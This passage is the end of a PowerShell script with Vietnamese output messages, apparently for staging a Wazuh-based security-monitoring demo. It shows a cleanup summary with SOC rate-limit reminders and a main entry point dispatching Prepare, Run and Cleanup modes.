        Write-Host "[i] Thu muc '$WazuhQuarantineDir' hien co $qCount file *.quarantined (khong tu xoa de giu lich su hoac tu xoa neu muon sach)."
    }

    Write-Host "`n[!] NHAC NGUONG SOC KHI QUAY NHIEU TAKE:" -ForegroundColor Cyan
    Write-Host "    - Wazuh FIM dedup cooldown: 60 giay cho cung cap (agent, file_path, sha256)." -ForegroundColor Yellow
    Write-Host "    - Blast-radius endpoint containment rate-limit: 5 lan / 300 giay (Man 3 dung 2 slot: Rule 92057 + Rule 554)." -ForegroundColor Yellow
    Write-Host "`n=== CLEANUP HOAN TAT ===" -ForegroundColor Green
}

# ============================================================================
# 4. DIEM VAO CHINH
# ============================================================================

try {
    Assert-SafeInputs

    switch ($Mode) {
        "Prepare" { Invoke-Prepare }
        "Run"     { Invoke-Run }
        "Cleanup" { Invoke-Cleanup }
    }
}
catch {
    Write-Host "`n[LOI] $($_.Exception.Message)" -ForegroundColor Red
    exit 1
}
